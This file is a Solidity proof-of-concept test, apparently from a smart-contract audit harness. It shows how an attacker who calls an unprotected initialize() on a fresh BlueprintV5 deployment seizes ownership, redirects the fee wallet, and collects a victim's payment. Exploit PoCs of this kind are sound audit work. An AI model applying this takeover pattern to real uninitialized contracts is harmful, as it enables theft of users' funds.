// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);

        // Closest realistic variant: the in-scope proxy was already initialized in setUp,
        // so reinitializer(5) is consumed. Deploy a fresh BlueprintV5 (the state a proxy
        // would be in if initialization were missed) and show anyone can seize it.
        BlueprintV5 fresh = new BlueprintV5();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(fresh));

        bool ok = _bypass("initialize", address(fresh), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "initialize failed");
        assertEq(fresh.owner(), attacker, "attacker did not gain ownership");

        vm.startPrank(attacker);
        fresh.setFeeCollectionWalletAddress(attacker);
        fresh.addPaymentAddress(address(mockToken));
        fresh.setCreateAgentTokenCost(address(mockToken), 100);
        vm.stopPrank();

        assertEq(fresh.feeCollectionWalletAddress(), attacker, "fee wallet not seized");

        mockToken.mint(victim, 1000);
        vm.startPrank(victim);
        mockToken.approve(address(fresh), 1000);
        fresh.createAgentWithToken(
            bytes32(uint256(1)), "proposal", address(0), "server", address(mockToken)
        );
        vm.stopPrank();

        assertEq(mockToken.balanceOf(attacker), 100, "attacker did not receive fee");
    }
}

